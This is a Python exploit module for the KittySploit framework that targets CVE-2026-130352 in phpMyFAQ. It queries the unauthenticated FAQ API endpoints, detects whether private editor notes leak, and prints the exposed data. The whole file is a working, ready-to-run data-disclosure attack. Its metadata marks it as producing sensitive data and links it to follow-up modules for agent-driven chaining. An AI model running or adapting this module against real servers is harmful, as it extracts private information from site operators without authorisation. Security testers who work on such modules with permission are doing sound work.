#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-130352 — phpMyFAQ unauthenticated FAQ notes disclosure."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "phpMyFAQ CVE-2026-130352 editor notes disclosure",
        "description": "Reads /api/v3.1/faqs or /api/v4.0/faqs for private notes field.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-130352"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-130352"],
        "tags": ["phpmyfaq", "disclosure", "cve-2026-130352", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/phpmyfaq_cve_2026_130352_detect"],
            },
        },
    }

    def run(self):
        for path in ("/api/v3.1/faqs", "/api/v4.0/faqs"):
            r = self.http_request(
                "GET",
                path,
                headers={"Accept": "application/json"},
                allow_redirects=False,
            )
            if not r or int(r.status_code or 0) != 200:
                continue
            body = r.text or ""
            ct = str(r.headers.get("Content-Type", "")).lower()
            if "json" not in ct:
                continue
            if "notes" in body and "solution_id" in body:
                print_success(f"FAQ API leaks notes at {path}")
                print_status(body[:800])
                self.set_info(severity="medium", cve="CVE-2026-130352", path=path)
                return True
        print_error("Notes not disclosed")
        return False